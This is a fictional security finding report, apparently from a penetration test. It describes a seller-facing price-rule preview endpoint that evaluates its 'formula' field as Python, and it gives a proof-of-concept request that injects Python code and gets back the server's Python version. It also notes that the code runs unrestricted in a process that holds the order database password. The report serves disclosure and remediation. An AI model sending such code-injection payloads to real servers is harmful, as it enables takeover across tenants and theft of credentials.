---
finding: OAFS-0059
finding_revision: 1
fictional: true
groups:
  - name: Price rules
    risk: critical
    rationale: >-
      Any seller could run code on the server that processes the orders of all sellers.
    modifiers:
      - id: crosses-tenant-boundary
      - id: code-runs-with-broad-access
    arrangement: single
    items:
      - type: http-endpoint
        values: {method: POST, path: /api/price-rules/preview, parameter: formula, role: Seller}
---

## Technical Details

The `formula` parameter of `POST /api/price-rules/preview` was evaluated as Python code. The following request ran a harmless expression:

```http
POST /api/price-rules/preview HTTP/1.1
Host: market.example.com
Content-Type: application/json

{"formula": "__import__('platform').python_version()"}
```

The response contained the result, which only the server could calculate:

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"result": "3.12.4"}
```

The code ran as the `pricing` account. Restrictions on the evaluated code: none. The environment of the process contained the password of the order database.
